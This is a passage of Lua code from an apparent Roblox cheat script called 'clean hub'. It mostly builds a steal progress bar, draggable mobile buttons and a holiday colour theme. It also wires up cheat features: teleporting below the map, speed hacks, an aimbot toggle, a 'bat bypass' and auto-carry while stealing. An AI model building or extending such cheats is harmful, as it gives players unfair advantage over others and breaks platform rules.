	round(tint,14)
	local tintGrad=Instance.new("UIGradient",tint)
	tintGrad.Color=ColorSequence.new({
		ColorSequenceKeypoint.new(0,Color3.fromRGB(90,6,16)),
		ColorSequenceKeypoint.new(0.55,Color3.fromRGB(14,3,5)),
		ColorSequenceKeypoint.new(1,Color3.fromRGB(40,4,10)),
	})
	tintGrad.Rotation=20
	local function syncBarBackground()
		local image=bgImage and bgImage.Image or""
		local visible=type(image)=="string"and image~=""
		barBg.Image=visible and image or""
		barBg.Visible=visible
		tint.BackgroundTransparency=visible and 0.3 or 0.55
	end
	syncBarBackground()
	if bgImage then
		bgImage:GetPropertyChangedSignal("Image"):Connect(syncBarBackground)
	end
	local gloss=Instance.new("Frame",panel)
	gloss.Size=UDim2.new(1,-28,0,1)
	gloss.Position=UDim2.new(0,14,0,1)
	gloss.BackgroundColor3=Color3.fromRGB(255,255,255)
	gloss.BackgroundTransparency=0.82
	gloss.BorderSizePixel=0
	gloss.ZIndex=ZB+2
	local scan=Instance.new("Frame",panel)
	scan.Size=UDim2.new(1,-28,0,10)
	scan.Position=UDim2.new(0,14,0,-10)
	scan.BackgroundColor3=Color3.fromRGB(255,255,255)
	scan.BorderSizePixel=0
	scan.ZIndex=ZB+2
	local scanGrad=Instance.new("UIGradient",scan)
	scanGrad.Rotation=90
	scanGrad.Transparency=NumberSequence.new({
		NumberSequenceKeypoint.new(0,1),
		NumberSequenceKeypoint.new(0.5,0.93),
		NumberSequenceKeypoint.new(1,1),
	})
	local led=Instance.new("Frame",panel)
	led.Size=UDim2.new(0,8,0,8)
	led.Position=UDim2.new(0,13,0,11)
	led.BackgroundColor3=TONE.off
	led.BorderSizePixel=0
	led.ZIndex=ZB+4
	round(led)
	local ledHalo=Instance.new("UIStroke",led)
	ledHalo.Color=TONE.off
	ledHalo.Thickness=3
	ledHalo.Transparency=0.7
	label(panel,{
		Size=UDim2.new(0,120,0,14),
		Position=UDim2.new(0,27,0,8),
		RichText=true,
		Text='clean <font color="#FF2233">hub</font>',
		TextColor3=INK,
		Font=Enum.Font.GothamBlack,
		TextSize=12,
		TextXAlignment=Enum.TextXAlignment.Left,
		ZIndex=ZB+4,
	})
	local status=label(panel,{
		Size=UDim2.new(0,100,0,14),
		Position=UDim2.new(1,-150,0,8),
		Text="OFF",
		TextColor3=TONE.off,
		Font=Enum.Font.GothamBlack,
		TextSize=10,
		TextXAlignment=Enum.TextXAlignment.Right,
		ZIndex=ZB+4,
	})
	local chip=Instance.new("Frame",panel)
	chip.Size=UDim2.new(0,34,0,16)
	chip.Position=UDim2.new(1,-46,0,7)
	chip.BackgroundColor3=Color3.fromRGB(255,255,255)
	chip.BorderSizePixel=0
	chip.ZIndex=ZB+5
	round(chip,8)
	local chipGrad=Instance.new("UIGradient",chip)
	local chipText=label(chip,{
		Size=UDim2.new(1,0,1,0),
		Text=Steal.settings.Mode,
		TextColor3=Color3.fromRGB(255,255,255),
		TextStrokeTransparency=0.6,
		Font=Enum.Font.GothamBlack,
		TextSize=10,
		ZIndex=ZB+6,
	})
	local track=Instance.new("Frame",panel)
	track.Size=UDim2.new(0,TRACK_W,0,TRACK_H)
	track.Position=UDim2.new(0,TRACK_X,0,TRACK_Y)
	track.BackgroundColor3=Color3.fromRGB(30,6,10)
	track.BorderSizePixel=0
	track.ZIndex=ZB+2
	round(track)
	local trackStroke=Instance.new("UIStroke",track)
	trackStroke.Color=TRACK_EDGE
	trackStroke.Thickness=1
	trackStroke.Transparency=0.35
	Steal.fill=Instance.new("Frame",track)
	Steal.fill.Size=UDim2.new(0,0,1,0)
	Steal.fill.BackgroundColor3=Color3.fromRGB(255,255,255)
	Steal.fill.BorderSizePixel=0
	Steal.fill.Visible=false
	Steal.fill.ZIndex=ZB+3
	round(Steal.fill)
	local fillGrad=Instance.new("UIGradient",Steal.fill)
	local fillGloss=Instance.new("Frame",Steal.fill)
	fillGloss.Size=UDim2.new(1,-6,0,4)
	fillGloss.Position=UDim2.new(0,3,0,2)
	fillGloss.BackgroundColor3=Color3.fromRGB(255,255,255)
	fillGloss.BackgroundTransparency=0.72
	fillGloss.BorderSizePixel=0
	fillGloss.Visible=false
	fillGloss.ZIndex=ZB+4
	round(fillGloss)
	local shine=Instance.new("Frame",Steal.fill)
	shine.Size=UDim2.new(1,0,1,0)
	shine.BackgroundColor3=Color3.fromRGB(255,255,255)
	shine.BorderSizePixel=0
	shine.ZIndex=ZB+4
	round(shine)
	local shineGrad=Instance.new("UIGradient",shine)
	shineGrad.Rotation=15
	shineGrad.Transparency=NumberSequence.new({
		NumberSequenceKeypoint.new(0,1),
		NumberSequenceKeypoint.new(0.4,1),
		NumberSequenceKeypoint.new(0.5,0.45),
		NumberSequenceKeypoint.new(0.6,1),
		NumberSequenceKeypoint.new(1,1),
	})
	for i=1,9 do
		local seg=Instance.new("Frame",track)
		seg.Size=UDim2.new(0,1,1,-6)
		seg.Position=UDim2.new(i/10,0,0,3)
		seg.BackgroundColor3=Color3.fromRGB(10,2,4)
		seg.BackgroundTransparency=0.5
		seg.BorderSizePixel=0
		seg.ZIndex=ZB+5
	end
	local notch=Instance.new("Frame",track)
	notch.Size=UDim2.new(0,2,1,6)
	notch.Position=UDim2.new(Steal.mvp and Steal.mvp.stopAt or 0.9,-1,0,-3)
	notch.BackgroundColor3=Color3.fromRGB(255,255,255)
	notch.BackgroundTransparency=0.3
	notch.BorderSizePixel=0
	notch.ZIndex=ZB+6
	round(notch)
	local head=Instance.new("Frame",track)
	head.AnchorPoint=Vector2.new(0.5,0.5)
	head.Size=UDim2.new(0,8,0,8)
	head.Position=UDim2.new(0,5,0.5,0)
	head.BackgroundColor3=Color3.fromRGB(255,255,255)
	head.BackgroundTransparency=1
	head.BorderSizePixel=0
	head.ZIndex=ZB+7
	round(head)
	local headGlow=Instance.new("UIStroke",head)
	headGlow.Color=RED
	headGlow.Thickness=4
	headGlow.Transparency=1
	Steal.pct=label(panel,{
		Size=UDim2.new(0,48,0,20),
		Position=UDim2.new(1,-60,0,25),
		Text="0%",
		TextColor3=MUTED,
		Font=Enum.Font.GothamBlack,
		TextSize=15,
		TextXAlignment=Enum.TextXAlignment.Right,
		ZIndex=ZB+4,
	})
	Steal.info=label(panel,{
		Size=UDim2.new(0,190,0,12),
		Position=UDim2.new(0,13,0,48),
		Text="-- FPS · -- MS · R --",
		TextColor3=MUTED,
		Font=Enum.Font.Code,
		TextSize=10,
		TextXAlignment=Enum.TextXAlignment.Left,
		ZIndex=ZB+4,
	})
	local distLbl=label(panel,{
		Size=UDim2.new(0,80,0,12),
		Position=UDim2.new(1,-92,0,48),
		Text="",
		TextColor3=MUTED,
		Font=Enum.Font.Code,
		TextSize=10,
		TextXAlignment=Enum.TextXAlignment.Right,
		ZIndex=ZB+4,
	})
	for _,d in ipairs(panel:GetDescendants())do
		if d:IsA("TextLabel")and d.TextStrokeTransparency>=1 then
			d.TextStrokeColor3=Color3.fromRGB(0,0,0)
			d.TextStrokeTransparency=0.35
		end
	end
	local function applyMode(mode)
		local seq=MODE_SEQ[mode]or MODE_SEQ.V2
		fillGrad.Color=seq
		chipGrad.Color=seq
		chipText.Text=mode
		notch.Visible=mode=="V2"
		headGlow.Color=MODE_ACCENT[mode]or RED
	end
	applyMode(Steal.settings.Mode)
	table.insert(Steal.modeListeners,applyMode)
	Theme.paint(pbFrame)
	table.insert(Theme.cb,function()
		palette()
		applyMode(Steal.settings.Mode)
	end)
	local clock,lastText,lastPct,lastDist=0,nil,-1,nil
	local flashColor,flashAt=nil,-10
	local renderConn
	renderConn=RunService.RenderStepped:Connect(function(dt)
		if not pbFrame.Parent then
			renderConn:Disconnect()
			return
		end
		clock+=dt
		local level,text,color,distance=0,"OFF",TONE.off,nil
		if Steal.sample then
			level,text,color,distance=Steal.sample(dt)
		end
		local active=text~="OFF"
		local busy=text=="STEALING"or text=="GET CLOSE"
		local width=level*TRACK_W
		Steal.fill.Visible=width>=1
		Steal.fill.Size=UDim2.new(level,0,1,0)
		fillGloss.Visible=width>12
		head.Position=UDim2.new(0,math.clamp(width-5,5,TRACK_W-5),0.5,0)
		local headPulse=0.5+0.5*math.sin(clock*9)
		head.BackgroundTransparency=width>4 and 0 or 1
		headGlow.Transparency=width>4 and(0.3+headPulse*0.45)or 1
		local pctValue=math.floor(level*100+0.5)
		if pctValue~=lastPct then
			lastPct=pctValue
			Steal.pct.Text=pctValue.."%"
		end
		Steal.pct.TextColor3=active and INK or MUTED
		if text~=lastText then
			lastText=text
			status.Text=text
			if text=="STOLEN!"or text=="MISSED"or text=="RETRY"then
				flashColor,flashAt=color,clock
				Steal.pct.TextSize=18
				TweenService:Create(Steal.pct,TweenInfo.new(0.35,Enum.EasingStyle.Back,Enum.EasingDirection.Out),
					{TextSize=15}):Play()
			end
		end
		status.TextColor3=color
		local ledLevel
		if text=="SCANNING"then
			ledLevel=0.45+0.55*(0.5+0.5*math.sin(clock*4))
		elseif text=="GET CLOSE"then
			ledLevel=(math.floor(clock*8)%2==0)and 1 or 0.25
		elseif active then
			ledLevel=1
		else
			ledLevel=0.35
		end
		led.BackgroundColor3=color
		led.BackgroundTransparency=1-ledLevel
		ledHalo.Color=color
		ledHalo.Transparency=1-ledLevel*0.4
		local spin=busy and 240 or(active and 70 or 20)
		edgeGrad.Rotation=(edgeGrad.Rotation+dt*spin)%360
		edge.Transparency=active and 0.05 or 0.45
		shineGrad.Offset=Vector2.new(((clock*(busy and 1.5 or 0.6))%2)-1,0)
		fillGrad.Offset=Vector2.new(math.sin(clock*2.2)*0.12,0)
		scan.Position=UDim2.new(0,14,(clock*0.35)%1.2-0.15,0)
		local flashAge=clock-flashAt
		if flashColor and flashAge<0.7 then
			glow.BackgroundColor3=flashColor
			glow.BackgroundTransparency=0.5+0.4*(flashAge/0.7)
			trackStroke.Color=flashColor
		else
			glow.BackgroundColor3=SHADOW
			glow.BackgroundTransparency=busy and(0.5+0.08*math.sin(clock*10))or(active and 0.6 or 0.75)
			trackStroke.Color=TRACK_EDGE
		end
		local distText=distance and string.format("%.1f st",distance)or""
		if distText~=lastDist then
			lastDist=distText
			distLbl.Text=distText
		end
		distLbl.TextColor3=text=="GET CLOSE"and TONE.approach or MUTED
	end)
	local dragInput,dragStart,startPos,startAbs=nil,nil,nil,nil
	pbFrame.InputBegan:Connect(function(input)
		local kind=input.UserInputType
		if dragInput and dragInput.UserInputState~=Enum.UserInputState.Begin
			and dragInput.UserInputState~=Enum.UserInputState.Change then
			dragInput=nil
		end
		if dragInput or State.uiLocked or(kind~=Enum.UserInputType.MouseButton1 and kind~=Enum.UserInputType.Touch)then
			return
		end
		dragInput,dragStart,startPos,startAbs=input,input.Position,pbFrame.Position,pbFrame.AbsolutePosition
	end)
	UIS.InputChanged:Connect(function(input)
		if not dragInput or not pbFrame.Parent then
			return
		end
		local follows=input==dragInput
			or(dragInput.UserInputType==Enum.UserInputType.MouseButton1
				and input.UserInputType==Enum.UserInputType.MouseMovement)
		if not follows then
			return
		end
		local d=input.Position-dragStart
		local dx,dy=d.X,d.Y
		local origin,area=Positions.screenArea(pbFrame)
		if origin then
			local size=pbFrame.AbsoluteSize
			dx=math.clamp(startAbs.X+dx,origin.X,origin.X+math.max(0,area.X-size.X))-startAbs.X
			dy=math.clamp(startAbs.Y+dy,origin.Y,origin.Y+math.max(0,area.Y-size.Y))-startAbs.Y
		end
		pbFrame.Position=UDim2.new(startPos.X.Scale,startPos.X.Offset+dx,startPos.Y.Scale,startPos.Y.Offset+dy)
	end)
	UIS.InputEnded:Connect(function(input)
		if not dragInput then
			return
		end
		local ended=input==dragInput
			or(dragInput.UserInputType==Enum.UserInputType.MouseButton1
				and input.UserInputType==Enum.UserInputType.MouseButton1)
		if ended then
			dragInput=nil
			if pbFrame.Parent then
				Positions.savePanel()
				Positions.saveStealBar()
			end
		end
	end)
	task.spawn(function()
		for _=1,20 do
			local root=pbFrame.Parent
			if not root then
				return
			end
			if root.ClassName~="ScreenGui"or root.AbsoluteSize.X>1 then
				break
			end
			task.wait(0.1)
		end
		Positions.fitStealBar()
	end)
end
task.spawn(function()
	task.wait(0.1)
	createProgressBar()
end)
task.spawn(function()
	local now=tick()
	local frameRateSamples={}
	local frameRate=60
	RunService.RenderStepped:Connect(function()
		local now2=tick()
		local delta=now2-now
		now=now2
		if delta>0 then
			table.insert(frameRateSamples,1/delta)
			if#frameRateSamples>30 then
				table.remove(frameRateSamples,1)
			end
			local sum=0
			for _,v in ipairs(frameRateSamples)do
				sum+=v
			end
			frameRate=sum/#frameRateSamples
		end
	end)
	local function radiusText(radius)
		if type(radius)~="number"then
			return"--"
		end
		if math.abs(radius-math.floor(radius+0.5))<0.05 then
			return tostring(math.floor(radius+0.5))
		end
		return string.format("%.1f",radius)
	end
	while true do
		local pingMs=0
		pcall(function()
			pingMs=LP:GetNetworkPing()*1000
		end)
		if Steal.info then
			local radius=Steal.activeRadius and Steal.activeRadius()or Steal.settings.StealRadius
			Steal.info.Text=string.format(
				"%d FPS · %d MS · R %s",
				math.floor(frameRate+0.5),
				math.floor(pingMs+0.5),
				radiusText(radius)
			)
		end
		task.wait(0.5)
	end
end)
local function teleportBelowMap(force)
	local char=LP.Character
	if not char then
		return
	end
	local root=char:FindFirstChild("HumanoidRootPart")
	if not root then
		return
	end
	local hum=char:FindFirstChildOfClass("Humanoid")
	if not hum then
		return
	end
	if not force then
		if hum.FloorMaterial~=Enum.Material.Air then
			return
		end
		if root.Position.Y<State.autoTpDownHeight then
			return
		end
	end
	root.CFrame=CFrame.new(root.Position.X,-7,root.Position.Z)*CFrame.Angles(0,select(2,root.CFrame:ToEulerAnglesYXZ()),0)
	root.AssemblyLinearVelocity=Vector3.zero
end
TpDown.now=function()
	pcall(teleportBelowMap,true)
end
TpDown.startAuto=function()
	if Conns.autoTpDown then
		return
	end
	Conns.autoTpDown=RunService.Heartbeat:Connect(function()
		if not State.autoTpDownEnabled then
			return
		end
		pcall(teleportBelowMap,false)
	end)
end
TpDown.stopAuto=function()
	if Conns.autoTpDown then
		Conns.autoTpDown:Disconnect()
		Conns.autoTpDown=nil
	end
end
function Speed.getActive()
	return State.laggerCarryEnabled and State.laggerCarrySpeed
		or State.laggerEnabled and State.laggerSpeed
		or State.speedToggled and State.carrySpeed
		or State.normalSpeed
end
function Speed.refreshLabel()
	local lagOn=State.laggerEnabled or State.laggerCarryEnabled
	local lagSub=State.laggerCarryEnabled and"Carry"or(State.laggerEnabled and"Normal"or"")
	local carrySub=""
	if not lagOn then
		carrySub=State.speedToggled and"Carry"or"Normal"
	end
	if Speed.carryRow then
		Speed.carryRow(State.speedToggled==true,carrySub)
	end
	if Speed.lagRow then
		Speed.lagRow(lagOn,lagSub)
	end
end
function Speed.set(carry,lagNormal,lagCarry)
	State.speedToggled=carry
	State.laggerEnabled=lagNormal
	State.laggerCarryEnabled=lagCarry
	if lagCarry then
		if State.autoLeftEnabled then
			State.autoLeftEnabled=false
			AutoPlay.stopLeft()
			if UI.stack.autoLeft then
				UI.stack.autoLeft.setOn(false)
			end
		end
		if State.autoRightEnabled then
			State.autoRightEnabled=false
			AutoPlay.stopRight()
			if UI.stack.autoRight then
				UI.stack.autoRight.setOn(false)
			end
		end
		if State.batAimbotToggled then
			State.batAimbotToggled=false
			Aimbot.stop()
			if UI.stack.aimbot then
				UI.stack.aimbot.setOn(false)
			end
		end
		if BatBypass.engineOn and BatBypass.stop then
			BatBypass.stop()
		end
	end
	if UI.stack.carrySpeed then
		UI.stack.carrySpeed.setOn(carry)
	end
	if UI.stack.lagger then
		UI.stack.lagger.setOn(lagNormal)
	end
	if UI.stack.lagguerSpeed then
		UI.stack.lagguerSpeed.setOn(lagCarry)
	end
	Speed.refreshLabel()
	Config.request()
end
function Speed.toggleCarry()
	if State.laggerEnabled or State.laggerCarryEnabled then
		Speed.set(true,false,false)
	else
		Speed.set(not State.speedToggled,false,false)
	end
end
function Speed.cycleLagger()
	if not(State.laggerEnabled or State.laggerCarryEnabled)then
		Speed.set(false,false,true)
	elseif State.laggerCarryEnabled then
		Speed.set(false,true,false)
	else
		Speed.set(false,false,true)
	end
end
Speed.refreshLabel()
-- Auto Carry: turns Carry Mode on while holding a brainrot and off when it is dropped
AutoCarry.active=false
function AutoCarry.holding()
	return LP:GetAttribute("Stealing")==true
end
function AutoCarry.update()
	if AutoCarry.holding()then
		if not State.autoCarryEnabled then
			return
		end
		-- lagger modes have their own carry speed: leave them alone
		if State.laggerEnabled or State.laggerCarryEnabled then
			return
		end
		if not State.speedToggled then
			AutoCarry.active=true
			Speed.set(true,false,false)
		end
	elseif AutoCarry.active then
		AutoCarry.active=false
		if State.speedToggled and not(State.laggerEnabled or State.laggerCarryEnabled)then
			Speed.set(false,false,false)
		end
	end
end
function AutoCarry.setEnabled(on)
	State.autoCarryEnabled=on==true
	if UI.toggles.autoCarry then
		UI.toggles.autoCarry(State.autoCarryEnabled)
	end
	if State.autoCarryEnabled then
		AutoCarry.update()
	end
end
LP:GetAttributeChangedSignal("Stealing"):Connect(function()
	pcall(AutoCarry.update)
end)
mobilePanel=Instance.new("Frame",floatingGui)
mobilePanel.Name="MobilePanel"
mobilePanel.Size=UDim2.new(0,PANEL_W,0,PANEL_H)
mobilePanel.BackgroundTransparency=1
mobilePanel.BorderSizePixel=0
mobilePanel.ZIndex=15
local panelDragMoved=false
local panelDrag=nil
local btnDrag=nil
local STACK_GRAD_OFF=ColorSequence.new({
	ColorSequenceKeypoint.new(0.00,Color3.fromRGB(60,8,14)),
	ColorSequenceKeypoint.new(0.35,Color3.fromRGB(24,4,7)),
	ColorSequenceKeypoint.new(0.70,Color3.fromRGB(10,2,4)),
	ColorSequenceKeypoint.new(1.00,Color3.fromRGB(0,0,0)),
})
local STACK_GRAD_ON=ColorSequence.new({
	ColorSequenceKeypoint.new(0.00,Color3.fromRGB(255,80,95)),
	ColorSequenceKeypoint.new(0.35,Color3.fromRGB(240,34,52)),
	ColorSequenceKeypoint.new(0.70,Color3.fromRGB(200,16,34)),
	ColorSequenceKeypoint.new(1.00,Color3.fromRGB(140,0,18)),
})
local function paintStackBtn(grad,label,stroke,on,image)
	grad.Color=Theme.seq(on and STACK_GRAD_ON or STACK_GRAD_OFF)
	image.ImageTransparency=on and 0.7 or MENU_BG_T
	label.TextColor3=WHITE_PURE
	stroke.Color=on and Theme.c(255,170,178)or C.rowBorder
	stroke.Thickness=on and 1.8 or 1
	stroke.Transparency=on and 0.05 or 0.45
end
for i,def in ipairs(stackDefs)do
	local btnFrame=Instance.new("Frame",mobilePanel)
	btnFrame.Name="StackBtn_"..def.key
	btnFrame.Size=UDim2.new(0,BTN_W,0,BTN_H)
	local defaultX=((i-1)%COLS)*(BTN_W+BTN_GAP)
	local defaultY=math.floor((i-1)/COLS)*(BTN_H+BTN_GAP+10)
	local savedBtn=State.buttonPositions[def.key]
	local btnX=type(savedBtn)=="table"and tonumber(savedBtn.x)or defaultX
	local btnY=type(savedBtn)=="table"and tonumber(savedBtn.y)or defaultY
	btnFrame.Position=UDim2.new(0,btnX,0,btnY)
	btnFrame.BackgroundColor3=WHITE_PURE
	btnFrame.BorderSizePixel=0
	btnFrame.ZIndex=16
	mkCorner(btnFrame,14)
	btnFrame.ClipsDescendants=true
	local btnStroke=mkStroke(btnFrame,C.rowBorder,1)
	local btnGrad=Instance.new("UIGradient",btnFrame)
	btnGrad.Rotation=90
	local tileMask=Instance.new("CanvasGroup",btnFrame)
	tileMask.Name="MenuImageMask"
	tileMask.Size=UDim2.new(1,0,1,0)
	tileMask.BackgroundTransparency=1
	tileMask.BorderSizePixel=0
	tileMask.ClipsDescendants=true
	tileMask.ZIndex=16
	mkCorner(tileMask,14)
	local tileImg=Instance.new("ImageLabel",tileMask)
	tileImg.Name="MenuImageBackground"
	tileImg.Size=UDim2.new(0,PANEL_W,0,PANEL_H)
	tileImg.Position=UDim2.new(0,-defaultX,0,-defaultY)
	tileImg.BackgroundTransparency=1
	tileImg.BorderSizePixel=0
	tileImg.ScaleType=Enum.ScaleType.Crop
	tileImg.ImageTransparency=MENU_BG_T
	tileImg.Image=Theme.bg()
	tileImg.ZIndex=16
	local nl=Instance.new("TextLabel",btnFrame)
	nl.Size=UDim2.new(1,0,1,0)
	nl.Position=UDim2.new(0,0,0,0)
	nl.BackgroundTransparency=1
	nl.Text=def.label
	pcall(function()
		nl.AutoLocalize=false
	end)
	nl.TextColor3=WHITE_PURE
	nl.Font=Enum.Font.GothamBlack
	nl.TextSize=10
	nl.TextWrapped=true
	nl.TextXAlignment=Enum.TextXAlignment.Center
	nl.ZIndex=17
	local btnState=false
	paintStackBtn(btnGrad,nl,btnStroke,false,tileImg)
	local function setOn(on)
		btnState=on
		paintStackBtn(btnGrad,nl,btnStroke,on,tileImg)
		if UI.menuToggles[def.key]then
			UI.menuToggles[def.key](on)
		end
	end
	UI.stack[def.key]={
		setOn=setOn,isOn=function()
			return btnState
		end,image=tileImg,
		frame=btnFrame,key=def.key,defaultPos=UDim2.new(0,defaultX,0,defaultY),baseX=defaultX,baseY=defaultY,
	}
	local function onTap()
		if State.editMode or panelDragMoved then
			return
		end
		if def.key=="tpDown"then
			TpDown.now()
			UI.stack.tpDown.flash()
			return
		end
		if def.key=="drop"then
			Drop.run()
			return
		end
		if def.key=="aimbot"then
			local newState=not btnState
			setOn(newState)
			State.batAimbotToggled=newState
			if newState then
				if State.autoLeftEnabled then
					State.autoLeftEnabled=false
					AutoPlay.stopLeft()
					if UI.stack.autoLeft then
						UI.stack.autoLeft.setOn(false)
					end
				end
				if State.autoRightEnabled then
					State.autoRightEnabled=false
					AutoPlay.stopRight()
					if UI.stack.autoRight then
						UI.stack.autoRight.setOn(false)
					end
				end
				pcall(Aimbot.start)
			else
				Aimbot.stop()
			end
			Config.request()
			return
		end
		if def.key=="lagguerSpeed"then
			Speed.set(false,false,not btnState)
			return
		end
		if def.key=="batBypass"then
			BatBypass.toggle()
			return
		end
		if def.key=="autoLeft"then
			local newState=not btnState
			if newState then
				AutoPlay.disableRight()
			end
			State.autoLeftEnabled=newState
			setOn(newState)
			if UI.toggles.autoLeft then
				UI.toggles.autoLeft(newState)
			end
			if newState then
				AutoPlay.startLeft()
			else
				AutoPlay.stopLeft()
			end
			Config.request()
			return
		end
		if def.key=="autoRight"then
			local newState=not btnState
			if newState then
				AutoPlay.disableLeft()
			end
			State.autoRightEnabled=newState
			setOn(newState)
			if UI.toggles.autoRight then
				UI.toggles.autoRight(newState)
			end
			if newState then
				AutoPlay.startRight()
			else
				AutoPlay.stopRight()
			end
			Config.request()
			return
		end
		if def.key=="carrySpeed"then
			Speed.set(not btnState,false,false)
			return
		end
		if def.key=="lagger"then
			Speed.set(false,not btnState,false)
			return
		end
	end
	local clickArea=Instance.new("TextButton",btnFrame)
	clickArea.Size=UDim2.new(1,0,1,0)
	clickArea.BackgroundTransparency=1
	clickArea.Text=""
	clickArea.ZIndex=18
	clickArea.AutoButtonColor=false
	UI.stack[def.key].tap=onTap
	local flashToken=0
	UI.stack[def.key].flash=function()
		flashToken+=1
		local token=flashToken
		setOn(true)
		task.delay(0.3,function()
			if token==flashToken then
				setOn(false)
			end
		end)
	end
	clickArea.MouseButton1Click:Connect(onTap)
	clickArea.MouseButton2Click:Connect(onTap)
	clickArea.InputBegan:Connect(function(inp)
		if inp.UserInputType~=Enum.UserInputType.MouseButton1 and inp.UserInputType~=Enum.UserInputType.Touch then
			return
		end
		panelDragMoved=false
		if State.uiLocked then
			return
		end
		if State.editMode then
			btnDrag={frame=btnFrame,img=tileImg,key=def.key,start=inp.Position,pos=btnFrame.Position}
		else
			panelDrag={start=inp.Position,pos=mobilePanel.Position}
		end
		inp.Changed:Connect(function()
			if inp.UserInputState~=Enum.UserInputState.End then
				return
			end
			if btnDrag and btnDrag.key==def.key then
				if panelDragMoved then
					local sc=math.max(buttonScalePercent/100,0.01)
					State.buttonPositions[def.key]={x=btnFrame.Position.X.Offset/sc,y=btnFrame.Position.Y.Offset/sc}
					task.spawn(Positions.savePanel)
				end
				btnDrag=nil
			end
			if panelDrag then
				panelDrag=nil
				if panelDragMoved then
					task.spawn(Positions.savePanel)
				end
			end
		end)
	end)
end
UIS.InputChanged:Connect(function(inp)
	if inp.UserInputType~=Enum.UserInputType.MouseMovement and inp.UserInputType~=Enum.UserInputType.Touch then
		return
	end
	if State.uiLocked then
		return
	end
	if btnDrag then
		local delta=inp.Position-btnDrag.start
		if not panelDragMoved and delta.Magnitude<4 then
			return
		end
		panelDragMoved=true
		local p=btnDrag.pos
		btnDrag.frame.Position=UDim2.new(0,p.X.Offset+delta.X,0,p.Y.Offset+delta.Y)
		return
	end
	if not panelDrag then
		return
	end
	local delta=inp.Position-panelDrag.start
	if not panelDragMoved and delta.Magnitude<5 then
		return
	end
	panelDragMoved=true
	local p=panelDrag.pos
	mobilePanel.Position=UDim2.new(p.X.Scale,p.X.Offset+delta.X,p.Y.Scale,p.Y.Offset+delta.Y)
end)
makeDraggable(mobilePanel)
if hasSavedPanel and Positions.panel
	and type(Positions.panel.XScale)=="number"and type(Positions.panel.XOffset)=="number"
	and type(Positions.panel.YScale)=="number"and type(Positions.panel.YOffset)=="number"then
	mobilePanel.Position=UDim2.new(Positions.panel.XScale,Positions.panel.XOffset,
		Positions.panel.YScale,Positions.panel.YOffset)
else
	mobilePanel.Position=DEFAULT_PANEL_POS
end
do
	-- ============================================================
	-- MODO NAVIDAD · izquierda rojo / derecha verde + luces de navidad
	-- ============================================================
	local XMAS_RED=Color3.fromRGB(235,30,45)
	local XMAS_GREEN=Color3.fromRGB(30,200,80)
	local XMAS_GOLD=Color3.fromRGB(255,210,70)
	local LIGHT_COLORS={
		Color3.fromRGB(255,45,60),
		Color3.fromRGB(40,230,90),
		Color3.fromRGB(255,210,60),
		Color3.fromRGB(70,150,255),
		Color3.fromRGB(255,140,40),
	}
	local bulbs={}
	local lightSets={}
	local watchConns={}
	local saved={}
	local written={}
	local edgeOriginal=nil
	local function shiftColor(c)
		local h,s,v=c:ToHSV()
		if s<0.07 then
			return c
		end
		local d=(h-0.985+0.5)%1-0.5
		if math.abs(d)>=0.09 then
			return c
		end
		return Color3.fromHSV((0.36+d)%1,s,v)
	end
	local function shiftSeq(seq)
		local changed=false
		local keys={}
		for i,p in ipairs(seq.Keypoints)do
			local c=shiftColor(p.Value)
			if c~=p.Value then
				changed=true
			end
			keys[i]=ColorSequenceKeypoint.new(p.Time,c)
		end
		return changed and ColorSequence.new(keys)or nil
	end
	local function sameValue(a,b)
		if typeof(a)~=typeof(b)then
			return false
		end
		if typeof(a)=="ColorSequence"then
			local ka,kb=a.Keypoints,b.Keypoints
			if #ka~=#kb then
				return false
			end
			for i=1,#ka do
				if ka[i].Time~=kb[i].Time or ka[i].Value~=kb[i].Value then
					return false
				end
			end
			return true
		end
		return a==b
	end
	local function isLight(obj)
		local o=obj
		for _=1,4 do
			if not o then
				return false
			end
			if o:GetAttribute("XmasLight")then
				return true
			end
			o=o.Parent
		end
		return false
	end
	local function propsOf(obj)
		if obj:IsA("UIStroke")or obj:IsA("UIGradient")then
			return{"Color"}
		end
		if obj:IsA("TextLabel")or obj:IsA("TextButton")or obj:IsA("TextBox")then
			return{"BackgroundColor3","TextColor3","TextStrokeColor3"}
		end
		if obj:IsA("ImageLabel")or obj:IsA("ImageButton")then
			return{"BackgroundColor3","ImageColor3"}
		end
		if obj:IsA("GuiObject")then
			return{"BackgroundColor3"}
		end
		return nil
	end
	local function processProp(obj,prop)
		local ok,value=pcall(function()
			return obj[prop]
		end)
		if not ok or value==nil then
			return
		end
		local green
		if typeof(value)=="ColorSequence"then
			green=shiftSeq(value)
		elseif typeof(value)=="Color3"then
			local c=shiftColor(value)
			if c~=value then
				green=c
			end
		else
			return
		end
		saved[obj]=saved[obj]or{}
		written[obj]=written[obj]or{}
		if green then
			saved[obj][prop]=value
			written[obj][prop]=green
			pcall(function()
				obj[prop]=green
			end)
		else
			local w=written[obj][prop]
			if w==nil or not sameValue(value,w)then
				saved[obj][prop]=nil
				written[obj][prop]=nil
			end
		end
	end
	local function watch(obj)
		if isLight(obj)then
			return
		end
		local props=propsOf(obj)
		if not props then
			return
		end
		for _,prop in ipairs(props)do
			processProp(obj,prop)
			local ok,sig=pcall(function()
				return obj:GetPropertyChangedSignal(prop)
			end)
			if ok and sig then
				table.insert(watchConns,sig:Connect(function()
					if Xmas.on then
						processProp(obj,prop)
					end
				end))
			end
		end
	end
	local function watchRoot(root)
		if not root then
			return
		end
		watch(root)
		for _,d in ipairs(root:GetDescendants())do
			watch(d)
		end
		table.insert(watchConns,root.DescendantAdded:Connect(function(d)
			task.defer(function()
				if Xmas.on and d.Parent then
					watch(d)
				end
			end)
		end))
	end
	local function unwatchAll()
		for _,c in ipairs(watchConns)do
			pcall(function()
				c:Disconnect()
			end)
		end
		watchConns={}
		for obj,props in pairs(saved)do
			for prop,red in pairs(props)do
				local w=written[obj]and written[obj][prop]
				pcall(function()
					if w==nil or sameValue(obj[prop],w)then
						obj[prop]=red
					end
				end)
			end
		end
		saved={}
		written={}
	end
	local function paintBulb(b,step)
		local col=LIGHT_COLORS[(b.idx+math.floor(step/3))%#LIGHT_COLORS+1]
		local lit=(b.idx+step)%2==0
		b.f.BackgroundColor3=col
		b.st.Color=col
		b.f.BackgroundTransparency=lit and 0 or 0.45
		b.st.Transparency=lit and 0.2 or 0.85
	end
	local function makeLights(parent,opts)
		if not parent then
			return nil
		end
		local holder=Instance.new("Frame")
		holder.Name="XmasLights"
		holder:SetAttribute("XmasLight",true)
		holder.BackgroundTransparency=1
		holder.BorderSizePixel=0
		holder.AnchorPoint=Vector2.new(0.5,0)
		holder.Position=opts.pos or UDim2.new(0.5,0,0,0)
